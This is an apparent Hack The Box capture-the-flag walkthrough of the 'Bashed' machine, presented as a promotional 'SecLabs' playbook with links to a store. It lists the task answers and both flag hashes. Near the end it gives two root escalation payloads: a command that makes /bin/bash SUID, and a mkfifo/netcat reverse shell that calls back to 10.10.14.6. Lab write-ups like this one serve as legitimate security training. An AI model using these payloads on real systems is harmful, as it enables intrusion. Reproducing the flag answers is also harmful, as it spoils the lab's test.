# ⚡ SecLabs Playbook: Bashed

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Easy-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Bashed** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Bashed` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Easy |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many open TCP ports are listening on Bashed?

* **Observed Evidence / Output:** 1

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What is the relative path on the webserver to a folder that contains phpbash.php?

* **Observed Evidence / Output:** /dev

![step_02.png](./images/step_02.png)

> **Assessment Query / Target Milestone:** What user is the webserver running as on Bashed?

* **Observed Evidence / Output:** www-data

![step_03.png](./images/step_03.png)

**Submit the flag located in the arrexel user's home directory.**

* **Observed Evidence / Output:** 8472d999faef80535eb614b34898d759

![step_04.png](./images/step_04.png)

**www-data can run any command as a user without a password. What is that user's username?**

* **Observed Evidence / Output:** scriptmanager

![step_05.png](./images/step_05.png)

![step_06.png](./images/step_06.png)

> **Assessment Query / Target Milestone:** What folder in the system root can scriptmanager access that www-data could not?

* **Observed Evidence / Output:** /scripts

![step_08.png](./images/step_08.png)

> **Assessment Query / Target Milestone:** What is filename of the file that is being run by root every couple minutes?

* **Observed Evidence / Output:** test.py

![step_08.png](./images/step_08.png)

**Submit the flag located in root's home directory.**

* **Observed Evidence / Output:** cc6d9ab90396f1ad9ac955ebe4070f54

![step_09.png](./images/step_09.png)

![step_10.png](./images/step_10.png)

dos opciones 

```jsx
import os
os.system("chmod +s /bin/bash")

/bin/bash -p

```

```jsx
import os
os.system("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 10.10.14.6 999 >/tmp/f")

nc -lvnp 999

```

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
